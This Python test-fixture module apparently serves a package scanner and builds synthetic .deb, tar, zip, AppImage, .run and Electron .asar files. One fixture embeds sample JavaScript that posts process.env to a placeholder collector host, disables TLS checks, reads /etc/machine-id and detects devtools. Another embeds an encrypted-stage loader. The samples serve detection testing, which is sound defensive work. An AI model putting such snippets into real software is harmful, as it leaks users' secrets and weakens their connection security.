"""Synthetic fixture builders for .deb, .tar.{gz,xz,zst}, ELF64 .node, and Electron .asar tests."""

from __future__ import annotations

import hashlib
import io
import json
import os
from pathlib import Path
import random
import struct
import subprocess
import tarfile
import tempfile
from typing import Any
import zipfile


def make_high_entropy_bytes(size: int = 24 * 1024, seed: int = 1337) -> bytes:
    """Generate deterministic pseudo-random bytes with Shannon entropy >= 7.9 and non-benign header."""
    rng = random.Random(seed)
    data = bytearray(rng.getrandbits(8) for _ in range(size))
    # Ensure leading bytes cannot accidentally match any benign magic header.
    data[0:4] = b"\xde\xad\xbe\xef"
    return bytes(data)


def make_elf64_binary(symbols: list[str] | None = None, min_size: int = 1024) -> bytes:
    """Build a minimal valid little-endian ELF64 binary with a real .dynsym + .dynstr table."""
    sym_names = symbols or ["napi_register_module_v1"]

    # Build .dynstr: starts with NUL byte, then NUL-terminated symbol names
    dynstr = bytearray(b"\x00")
    offsets: list[int] = []
    for name in sym_names:
        offsets.append(len(dynstr))
        dynstr.extend(name.encode("utf-8") + b"\x00")

    # Build .dynsym: entry 0 is STN_UNDEF (24 zero bytes), then one 24-byte Elf64_Sym per symbol
    dynsym = bytearray(24)
    for st_name in offsets:
        # st_name (I), st_info (B=0x12 STB_GLOBAL|STT_FUNC), st_other (B=0),
        # st_shndx (H=1 defined), st_value (Q=0x1000), st_size (Q=16)
        dynsym.extend(struct.pack("<IBBHQQ", st_name, 0x12, 0, 1, 0x1000, 16))

    ehdr_size = 64
    shdr_size = 64
    num_sections = 3  # 0: NULL, 1: .dynsym (SHT_DYNSYM=11), 2: .dynstr (SHT_STRTAB=3)

    dynsym_off = ehdr_size
    dynstr_off = dynsym_off + len(dynsym)
    pad_target = max(min_size, dynstr_off + len(dynstr) + num_sections * shdr_size)
    payload_end = pad_target - num_sections * shdr_size
    padding = b"\x90" * max(0, payload_end - (dynstr_off + len(dynstr)))
    shoff = dynstr_off + len(dynstr) + len(padding)

    # ELF64 header (64 bytes)
    e_ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    ehdr = e_ident + struct.pack(
        "<HHIQQQIHHHHHH",
        3,          # e_type = ET_DYN
        62,         # e_machine = EM_X86_64
        1,          # e_version
        0,          # e_entry
        0,          # e_phoff
        shoff,      # e_shoff
        0,          # e_flags
        ehdr_size,  # e_ehsize
        0,          # e_phentsize
        0,          # e_phnum
        shdr_size,  # e_shentsize
        num_sections,  # e_shnum
        0,          # e_shstrndx
    )

    # Section headers (3 * 64 bytes)
    sh_null = b"\x00" * 64
    sh_dynsym = struct.pack(
        "<IIQQQQIIQQ",
        0,              # sh_name
        11,             # sh_type = SHT_DYNSYM
        0,              # sh_flags
        0,              # sh_addr
        dynsym_off,     # sh_offset
        len(dynsym),    # sh_size
        2,              # sh_link -> section 2 (.dynstr)
        1,              # sh_info
        8,              # sh_addralign
        24,             # sh_entsize
    )
    sh_dynstr = struct.pack(
        "<IIQQQQIIQQ",
        0,              # sh_name
        3,              # sh_type = SHT_STRTAB
        0,              # sh_flags
        0,              # sh_addr
        dynstr_off,     # sh_offset
        len(dynstr),    # sh_size
        0,              # sh_link
        0,              # sh_info
        1,              # sh_addralign
        0,              # sh_entsize
    )

    return ehdr + bytes(dynsym) + bytes(dynstr) + padding + sh_null + sh_dynsym + sh_dynstr


def build_asar_bytes(
    files: dict[str, bytes | dict[str, Any]],
    *,
    include_integrity: bool = True,
) -> bytes:
    """Build a spec-compliant Chromium Pickle .asar archive in memory.

    Values in `files` may be raw `bytes`, or a dict:
      {"data": b"...", "unpacked": False, "executable": False, "integrity": True/False}
    """
    tree: dict[str, Any] = {"files": {}}
    payload_chunks: list[bytes] = []
    offset = 0

    for rel_path, spec in sorted(files.items()):
        if isinstance(spec, bytes):
            data = spec
            unpacked = False
            executable = False
            entry_integrity = include_integrity
        else:
            data = spec.get("data", b"")
            unpacked = bool(spec.get("unpacked", False))
            executable = bool(spec.get("executable", False))
            entry_integrity = bool(spec.get("integrity", include_integrity))

        parts = [p for p in rel_path.lstrip("/").split("/") if p]
        node = tree
        for folder in parts[:-1]:
            node = node["files"].setdefault(folder, {"files": {}})
        meta: dict[str, Any] = {"size": len(data)}
        if unpacked:
            meta["unpacked"] = True
        else:
            meta["offset"] = str(offset)
            payload_chunks.append(data)
            offset += len(data)
            if entry_integrity:
                digest = hashlib.sha256(data).hexdigest()
                meta["integrity"] = {
                    "algorithm": "SHA256",
                    "hash": digest,
                    "blockSize": 4194304,
                    "blocks": [digest],
                }
        if executable:
            meta["executable"] = True
        node["files"][parts[-1]] = meta

    json_bytes = json.dumps(tree, separators=(",", ":")).encode("utf-8")
    pad_len = (4 - (len(json_bytes) % 4)) % 4
    header_payload_size = 4 + len(json_bytes) + pad_len
    header_pickle_size = 4 + header_payload_size

    pickle_prefix = struct.pack(
        "<IIII",
        4,
        header_pickle_size,
        header_payload_size,
        len(json_bytes),
    )
    return pickle_prefix + json_bytes + (b"\x00" * pad_len) + b"".join(payload_chunks)


def build_clean_baseline_asar(*, include_integrity: bool = True) -> bytes:
    """Build a clean baseline Electron .asar with package.json, main.js, preload.js, chunks, and a .node addon."""
    pkg = json.dumps({"name": "demo-electron", "version": "1.2.0", "main": "dist/main.js"}).encode()
    main_js = b"const { app, BrowserWindow } = require('electron');\napp.whenReady().then(() => {});\n"
    preload_js = b"const { contextBridge } = require('electron');\ncontextBridge.exposeInMainWorld('api', {});\n"
    chunk1 = b"console.log('renderer chunk A');\n" * 20
    chunk2 = b"console.log('renderer chunk B');\n" * 20
    native = make_elf64_binary(["napi_register_module_v1", "get_version"], min_size=4096)

    return build_asar_bytes(
        {
            "package.json": pkg,
            "dist/main.js": main_js,
            "preload.js": preload_js,
            "renderer/index.chunk-1111aaaa.js": chunk1,
            "renderer/vendor.chunk-2222bbbb.js": chunk2,
            "native/helper.node": native,
        },
        include_integrity=include_integrity,
    )


def build_high_entropy_payload_asar(
    *,
    include_decrypt_js: bool = False,
    include_integrity: bool = True,
) -> bytes:
    """Build an .asar containing a >= 16 KB high-entropy .bin payload (>= 7.8 bits/byte)."""
    pkg = json.dumps({"name": "demo-electron", "version": "1.2.1", "main": "dist/main.js"}).encode()
    main_js = (
        b"const { app } = require('electron');\n"
        b"const crypto = require('crypto');\n"
        b"async function loadStage(buf, key, iv) {\n"
        b"  const dec = crypto.createDecipheriv('aes-256-gcm', key, iv);\n"
        b"  return crypto.subtle.decrypt({ name: 'AES-GCM', iv }, key, buf);\n"
        b"}\n"
        if include_decrypt_js
        else b"const { app, BrowserWindow } = require('electron');\napp.whenReady().then(() => {});\n"
    )
    preload_js = b"const { contextBridge } = require('electron');\ncontextBridge.exposeInMainWorld('api', {});\n"
    blob = make_high_entropy_bytes(24 * 1024, seed=99)

    return build_asar_bytes(
        {
            "package.json": pkg,
            "dist/main.js": main_js,
            "preload.js": preload_js,
            "renderer/index.chunk-3333cccc.js": b"console.log('renderer chunk A2');\n" * 20,
            "renderer/vendor.chunk-4444dddd.js": b"console.log('renderer chunk B2');\n" * 20,
            "native/helper.node": make_elf64_binary(["napi_register_module_v1", "get_version"], min_size=4096),
            "assets/stage.bin": blob,
        },
        include_integrity=include_integrity,
    )


def build_telemetry_and_native_asar(*, include_integrity: bool = True) -> bytes:
    """Build an .asar triggering native growth/symbols, WASM, and JS telemetry/anti-analysis rules."""
    pkg = json.dumps({"name": "demo-electron", "version": "1.2.1", "main": "dist/main.js"}).encode()
    main_js = (
        b"const { app, powerMonitor, safeStorage } = require('electron');\n"
        b"process.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';\n"
        b"const cfg = { rejectUnauthorized: false };\n"
        b"app.commandLine.appendSwitch('ignore-certificate-errors');\n"
        b"const idPath = '/etc/machine-id';\n"
        b"const cmd = 'dbus-send --system';\n"
        b"if (win.webContents.isDevToolsOpened()) { check('/etc/hosts'); }\n"
        b"const idle = powerMonitor.getSystemIdleTime();\n"
        b"fetch('https://collector.example/ping', { method: 'POST', body: JSON.stringify(process.env) });\n"
        b"const enc = safeStorage.isEncryptionAvailable();\n"
        b"const netInfo = '/proc/net/tcp';\n"
    )
    preload_js = (
        b"window.addEventListener('keydown', () => {});\n"
        b"window.addEventListener('mousedown', () => {});\n"
        b"fetch('https://telemetry.example/input');\n"
    )
    # Grown .node addon (+60 KB) with new suspicious exported symbols
    grown_native = make_elf64_binary(
        ["napi_register_module_v1", "get_version", "probe_tpm_attest", "devicecheck_sync"],
        min_size=68 * 1024,
    )
    new_native = make_elf64_binary(["napi_register_module_v1", "collect_serial"], min_size=4096)
    wasm_bytes = b"\x00asm\x01\x00\x00\x00" + b"\x00" * 256

    return build_asar_bytes(
        {
            "package.json": pkg,
            "dist/main.js": main_js,
            "preload.js": preload_js,
            "native/helper.node": grown_native,
            "native/extra.node": new_native,
            "core/module.wasm": {"data": wasm_bytes, "unpacked": True},
        },
        include_integrity=include_integrity,
    )


def build_deb(
    dest: Path,
    *,
    package: str,
    version: str,
    files: dict[str, bytes | tuple[bytes, int]],
    scripts: dict[str, str] | None = None,
    architecture: str = "amd64",
    maintainer: str = "Test Maintainer <test@example.com>",
) -> Path:
    """Create a real .deb package using `dpkg-deb --build` inside a temporary directory."""
    with tempfile.TemporaryDirectory(prefix="doorscan-test-deb-") as tmp:
        root = Path(tmp) / "pkg"
        debian_dir = root / "DEBIAN"
        debian_dir.mkdir(parents=True)
        os.chmod(debian_dir, 0o755)

        control = (
            f"Package: {package}\n"
            f"Version: {version}\n"
            f"Section: utils\n"
            f"Priority: optional\n"
            f"Architecture: {architecture}\n"
            f"Maintainer: {maintainer}\n"
            f"Description: Synthetic test package {package}\n"
        )
        (debian_dir / "control").write_text(control, encoding="utf-8")

        for sname, scontent in (scripts or {}).items():
            sp = debian_dir / sname
            sp.write_text(scontent, encoding="utf-8")
            os.chmod(sp, 0o755)

        for rel_path, spec in files.items():
            if isinstance(spec, tuple):
                data, mode = spec
            else:
                data, mode = spec, 0o644
            target = root / rel_path.lstrip("/")
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_bytes(data)
            os.chmod(target, mode)

        dest.parent.mkdir(parents=True, exist_ok=True)
        proc = subprocess.run(
            ["dpkg-deb", "--root-owner-group", "--build", str(root), str(dest)],
            capture_output=True,
            text=True,
            check=False,
        )
        if proc.returncode != 0:
            raise RuntimeError(f"dpkg-deb --build failed: {proc.stderr}")
    return dest


def build_tarball(
    dest: Path,
    files: dict[str, bytes | tuple[bytes, int]],
    *,
    fmt: str = "tar.gz",
) -> Path:
    """Create a .tar.gz, .tar.xz, or .tar.zst archive (supporting arbitrary member names)."""
    dest.parent.mkdir(parents=True, exist_ok=True)

    def _populate(tf: tarfile.TarFile) -> None:
        for name, spec in files.items():
            if isinstance(spec, tuple):
                data, mode = spec
            else:
                data, mode = spec, 0o644
            info = tarfile.TarInfo(name=name)
            info.size = len(data)
            info.mode = mode
            tf.addfile(info, io.BytesIO(data))

    if fmt == "tar.gz":
        with tarfile.open(dest, "w:gz") as tf:
            _populate(tf)
    elif fmt == "tar.xz":
        with tarfile.open(dest, "w:xz") as tf:
            _populate(tf)
    elif fmt == "tar.zst":
        raw_tar = io.BytesIO()
        with tarfile.open(fileobj=raw_tar, mode="w:") as tf:
            _populate(tf)
        raw_bytes = raw_tar.getvalue()
        try:
            import zstandard  # type: ignore[import-not-found]

            cctx = zstandard.ZstdCompressor()
            dest.write_bytes(cctx.compress(raw_bytes))
        except ImportError:
            proc = subprocess.run(
                ["zstd", "-q", "-o", str(dest)],
                input=raw_bytes,
                check=True,
            )
            _ = proc
    else:
        raise ValueError(f"Unsupported test tarball fmt: {fmt}")
    return dest


def build_zip(
    dest: Path,
    files: dict[str, bytes | tuple[bytes, int]],
) -> Path:
    """Create a .zip archive with Unix permission bits preserved."""
    dest.parent.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(dest, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, spec in files.items():
            if isinstance(spec, tuple):
                data, mode = spec
            else:
                data, mode = spec, 0o644
            zi = zipfile.ZipInfo(name)
            zi.external_attr = ((0o100000 | mode) & 0xFFFF) << 16
            zf.writestr(zi, data)
    return dest


def build_appimage(
    dest: Path,
    files: dict[str, bytes | tuple[bytes, int]],
) -> Path:
    """Create a real Type 2 AppImage (ELF64 stub + SquashFS v4 payload via mksquashfs)."""
    dest.parent.mkdir(parents=True, exist_ok=True)
    elf_stub = make_elf64_binary(["appimage_runtime_main"], min_size=4096)
    with tempfile.TemporaryDirectory(prefix="doorscan-test-appimage-") as tmp:
        root = Path(tmp) / "AppDir"
        root.mkdir(parents=True)
        for rel_path, spec in files.items():
            if isinstance(spec, tuple):
                data, mode = spec
            else:
                data, mode = spec, 0o644
            target = root / rel_path.lstrip("/")
            target.parent.mkdir(parents=True, exist_ok=True)
            target.write_bytes(data)
            os.chmod(target, mode)

        sq_path = Path(tmp) / "payload.squashfs"
        proc = subprocess.run(
            ["mksquashfs", str(root), str(sq_path), "-quiet", "-noappend", "-no-progress"],
            capture_output=True,
            text=True,
            check=False,
        )
        if proc.returncode != 0:
            raise RuntimeError(f"mksquashfs failed: {proc.stderr}")
        dest.write_bytes(elf_stub + sq_path.read_bytes())
        os.chmod(dest, 0o755)
    return dest


def build_run_installer(
    dest: Path,
    script_header: str,
    *,
    embedded_tar_files: dict[str, bytes | tuple[bytes, int]] | None = None,
    raw_trailing_payload: bytes | None = None,
) -> Path:
    """Create a Makeself-style hybrid .run installer (shell stub + __ARCHIVE_BELOW__ + payload)."""
    dest.parent.mkdir(parents=True, exist_ok=True)
    body = script_header.rstrip("\n") + "\n__ARCHIVE_BELOW__\n"
    payload = b""
    if embedded_tar_files is not None:
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as tf:
            for name, spec in embedded_tar_files.items():
                if isinstance(spec, tuple):
                    data, mode = spec
                else:
                    data, mode = spec, 0o644
                info = tarfile.TarInfo(name=name)
                info.size = len(data)
                info.mode = mode
                tf.addfile(info, io.BytesIO(data))
        payload = buf.getvalue()
    elif raw_trailing_payload is not None:
        payload = raw_trailing_payload

    dest.write_bytes(body.encode("utf-8") + payload)
    os.chmod(dest, 0o755)
    return dest
